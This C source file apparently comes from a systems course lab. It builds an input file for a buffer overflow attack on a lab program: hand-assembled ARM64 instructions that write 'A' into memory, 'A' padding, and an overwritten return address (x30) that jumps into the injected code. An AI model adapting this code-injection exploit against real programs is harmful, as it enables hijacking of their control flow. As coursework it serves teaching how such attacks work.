/*--------------------------------------------------------------------*/
/* createdataA.c                                                      */
/* Author: Vincent Liu, Rashmiya Hasan                                */
/*--------------------------------------------------------------------*/

#include <stdio.h>
#include "miniassembler.h"

int main() {
    FILE* psFile;
    unsigned int adrCode;
    unsigned int movCode;
    unsigned int storeCode;
    unsigned int branchCode;
    unsigned long targetAddr = 0x420065;
    unsigned int A = 65;
    int buffer;
    char name[] = "Vince & Rash";

    psFile = fopen("dataA", "w");

    fwrite(&name, sizeof(char), sizeof name, psFile);

    adrCode = MiniAssembler_adr(0, 0x420044, 0x420065);
    fwrite(&adrCode, sizeof(unsigned int), 1, psFile);

    movCode = MiniAssembler_mov(1, A);
    fwrite(&movCode, sizeof(unsigned int), 1, psFile);

    storeCode = MiniAssembler_strb(1, 0);
    fwrite(&storeCode, sizeof(unsigned int), 1, psFile);

    branchCode = MiniAssembler_b(0x40089c, 0x420071);
    fwrite(&branchCode, sizeof(unsigned int), 1, psFile);

    for (buffer = 28; buffer < 48; buffer++) {
        fputc('A', psFile);
    }

    /*writes the new x30 address into the 48th byte*/
    fwrite(&targetAddr, sizeof(unsigned long), 1, psFile);

    fputc('\n', psFile);
    fclose(psFile);

    return 0;
}